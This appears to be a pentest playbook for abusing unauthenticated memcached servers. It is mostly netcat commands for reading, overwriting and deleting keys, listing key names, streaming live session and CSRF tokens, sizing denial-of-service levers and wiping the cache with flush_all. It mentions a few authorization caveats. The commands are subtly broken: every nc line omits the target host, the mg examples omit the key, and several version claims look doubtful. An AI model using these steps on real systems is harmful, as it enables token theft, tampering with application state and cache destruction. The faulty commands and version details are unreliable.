# Memcache Text-Protocol Field Playbook

Target surface: unauthenticated memcached text protocol on TCP/UDP 11211. No credentials exist on stock builds (SASL `-S` is opt-in, 1.4.31+), so reachability == access.

## Preconditions and version gating

| Technique | Requires | Detect failure |
|---|---|---|
| Raw `set`/`get` | Any memcached | n/a |
| `stats slabs`, `stats items` | 1.4.x+ (`items` since 1.4.2) | `ERROR` / `UNKNOWN COMMAND` |
| `stats cachedump` | < 1.4.x only (removed later) | `ERROR` |
| `mg` (meta get) | 1.4.6+ | `ERROR` |
| `watch fetchers mutations` | 1.4.8+ | `ERROR` |
| `lru_crawler metadump all` | 1.4.31+ (not built with `no_lru_crawler`) | `ERROR` / `CLIENT_ERROR` |

Always fingerprint before choosing a technique:

```bash
printf 'version\r\n' | nc -w 2 11211
```

Prefer TCP over UDP (UDP 11211 is often open with `-U 0` to disable it, and UDP has no session semantics). All commands terminate with `\r\n`; raw storage commands require CRLF after *both* the header and the declared value bytes.

## Authenticationless read/write

**When to use:** Confirm control of the cache, establish or corrupt application state, and validate that the instance accepts writes.

Actions:
1. Read a key: `get <key>` — miss returns `END` with no value.
2. Write a key unconditionally: `set <key> <flags> <exptime> <bytes>` then send exactly `<bytes>` of data plus CRLF. `flags` = arbitrary integer (opaque), `exptime` = seconds (0 = never).
3. Create-only: `add <key> <flags> <exptime> <bytes>` — succeeds only if the key is absent.
4. Overwrite-only: `replace <key> <flags> <exptime> <bytes>` — succeeds only if the key exists.
5. Concatenate: `append`/`prepend <key> <flags> <exptime> <bytes>`.
6. Delete: `delete <key>`.
7. Numeric mutation: `incr <key> <delta>` / `decr <key> <delta>` — fails on non-numeric values; treated as unsigned.

```bash
printf 'set mykey 0 60 4\r\ndata\r\n' | nc -w 2 11211
printf 'get mykey\r\n' | nc -w 2 11211
printf 'add newkey 0 60 5\r\nhello\r\n' | nc -w 2 11211
printf 'replace mykey 0 60 4\r\nevil\r\n' | nc -w 2 11211
printf 'append mykey 0 60 2\r\nxx\r\n' | nc -w 2 11211
printf 'prepend mykey 0 60 2\r\nxx\r\n' | nc -w 2 11211
printf 'incr mykey 2\r\n' | nc -w 2 11211
printf 'decr mykey 5\r\n' | nc -w 2 11211
printf 'delete mykey\r\n' | nc -w 2 11211
```

Treat `set`/`replace`/`delete`/`flush_all` as destructive: confirm the blast radius before running them against a live application cache.

## Value retrieval with `mg` (meta get)

**When to use:** `get` is refused or the key contains spaces/control bytes; you need TTL without mutating LRU position.

Actions:
1. Send `mg <key> <flags>` — `mg` accepts exactly one key per request.
2. Add `v` for value, `t` for remaining TTL, `u` to avoid marking the item as fetched (still an active read), `b` to base64-encode the returned bytes.
3. A miss returns `EN` instead of a value.
4. For keys that cannot be sent as one ASCII token, base64-encode the key bytes and use the `b` flag.

```bash
printf 'mg v t u\r\n' | nc -w 2 11211
printf 'mg b v t u\r\n' | nc -w 2 11211
```

Keep returned values out of shared logs.

## Key enumeration with `lru_crawler metadump`

**When to use:** 1.4.31+ instance and you need a snapshot of key names, sizes, CAS, and expiry — `stats items` gives counts only, not names.

Actions:
1. Confirm support: `version` ≥ 1.4.31 and no `no_lru_crawler` build option.
2. Dump all metadata: `lru_crawler metadump all`.
3. Parse the `key=` field; keys in the dump are URI-encoded — decode `%NN` escapes before use.
4. Fall back to per-slab `stats cachedump <slab_id> <limit>` on pre-1.4.31 builds.

```bash
printf 'lru_crawler metadump all\r\n' | nc -w 5 11211
```

Metadump lines carry `key=`, `exp=`, `la=` (last access), `cas=`, `fetch=`, `cls=`, `size=`. Unlike `watch`, this is a point-in-time snapshot.

## Live key observation with `watch`

**When to use:** You need to observe keys as the application writes them (session tokens, CSRF tokens, queues), not a static snapshot.

Actions:
1. Open a session and send `watch fetchers mutations`; the server replies `OK` and streams events until the connection closes.
2. Hold the connection open for the observation window, then close it.
3. Parse `key=` and `status=` fields for fetches and stores, including read misses. Cached values are **not** emitted.
4. Keys are URI-encoded; decode before lookup. Fetch logs include internal lookups caused by writes — expect self-generated noise.

```bash
{ printf 'watch fetchers mutations\r\n'; sleep 30; } | nc -w 35 11211
```

After identifying a key, retrieve its value and TTL with `mg`.

## Traffic and health statistics

**When to use:** Establish impact and abuse potential (write volume, hit ratio, connection count) before deciding whether to exfiltrate or manipulate data.

```bash
printf 'stats\r\n' | nc -w 2 11211
```

| Counter | Meaning | Pentest read |
|---|---|---|
| `curr_connections` / `total_connections` | live / cumulative clients | concurrent users |
| `cmd_get` / `cmd_set` | get / set command counts | cache write ratio |
| `get_hits` / `get_misses` | cache hit ratio | caching effectiveness |
| `evictions` | items evicted for space | memory pressure; rising = DoS-prone |
| `bytes_read` / `bytes_written` | network volume | exfil/egress potential |
| `limit_maxbytes` | memory ceiling | overwrite-related crash risk |
| `curr_items` / `total_items` | live / lifetime item counts | dataset size |
| `version` / `threads` / `pointer_size` | build fingerprint | CVE targeting |

Reset counters after a baseline to measure your own footprint: `printf 'stats reset\r\n' | nc -w 2 11211`.

## Memory, slab, and eviction analysis

**When to use:** Determine whether the instance is memory-constrained (a DoS lever) and which slabs hold live data.

Actions:
1. `stats slabs` — per-slab `chunk_size`, `total_chunks`, `used_chunks`, `free_chunks`, plus `active_slabs` and `total_malloced`.
2. `stats malloc` — higher-level allocation detail.
3. `stats items` — per-slab item counts (`items:<slab>:number`, `:age`); confirms which slabs hold objects without exposing key names.
4. `stats sizes` — size histogram; `stats detail` — per-slab detail.
5. Watch `evictions`: if the instance has headroom the counter stays 0 or flat; a rising counter means writes are already reclaiming space.

```bash
printf 'stats slabs\r\n' | nc -w 2 11211
printf 'stats malloc\r\n' | nc -w 2 11211
printf 'stats items\r\n' | nc -w 2 11211
printf 'stats sizes\r\n' | nc -w 2 11211
printf 'stats detail\r\n' | nc -w 2 11211
```

## Destructive / state-altering operations

**When to use:** Only with explicit authorization and after capturing evidence. These break application sessions and cached state.

| Command | Effect | Notes |
|---|---|---|
| `flush_all` | invalidates all items immediately | global cache wipe; session invalidation |
| `flush_all <seconds>` | delayed invalidation | `flush_all 900` = wipe in 15 min |
| `flush_all no_delay` | immediate wipe, no delay | 1.4.x+ |
| `verbosity <level>` | raises log verbosity | may surface keys/errors in logs; 0 = quiet, 2 = debug |
| `quit` | terminates the session | closes connection |

```bash
printf 'flush_all\r\n' | nc -w 2 11211
printf 'flush_all 900\r\n' | nc -w 2 11211
printf 'verbosity 0\r\n' | nc -w 2 11211
printf 'quit\r\n' | nc -w 2 11211
```

## Command reference

| Command | Description | Example |
|---|---|---|
| get | Reads a value | `get mykey` |
| set | Set a key unconditionally | `set mykey 0 60 4` + 4-byte value (CRLF line endings) |
| add | Add a new key | `add newkey 0 60 5` |
| replace | Overwrite existing key | `replace key 0 60 5` |
| append | Append data to existing key | `append key 0 60 15` |
| prepend | Prepend data to existing key | `prepend key 0 60 15` |
| incr | Increments numerical key value by given number | `incr mykey 2` |
| decr | Decrements numerical key value by given number | `decr mykey 5` |
| delete | Deletes an existing key | `delete mykey` |
| flush_all | Invalidate all items immediately | `flush_all` |
| flush_all | Invalidate all items in n seconds | `flush_all 900` |
| stats | Prints general statistics | `stats` |
| | Prints memory statistics | `stats slabs` |
| | Print higher level allocation statistics | `stats malloc` |
| | Print info on items | `stats items` |
| | | `stats detail` |
| | | `stats sizes` |
| | Resets statistics counters | `stats reset` |
| lru_crawler metadump | Dump (most of) the metadata for (all of) the items in the cache | `lru_crawler metadump all` |
| version | Prints server version | `version` |
| verbosity | Increases log level | `verbosity` |
| quit | Terminate session | `quit` |

## Execution notes

- Send CRLF-terminated commands; use `nc -w 2` (short timeout) so an idle or streaming server does not hang the harness.
- Responses to `stats*` end with a standalone `END` line — use it as the delimiter when parsing.
- Session-oriented commands (`watch`, `lru_crawler metadump`) need a longer timeout (`-w 5`, `-w 35`).
- A `set` with a wrong declared byte count desynchronizes the connection: the server treats the remainder of your payload as the next command. Always use `printf` with an exact byte count (e.g. `4` for `data`), and prefer one connection per operation.
- Do not paste harvested values into shared logs or shell history; write them to a local file with restricted permissions.
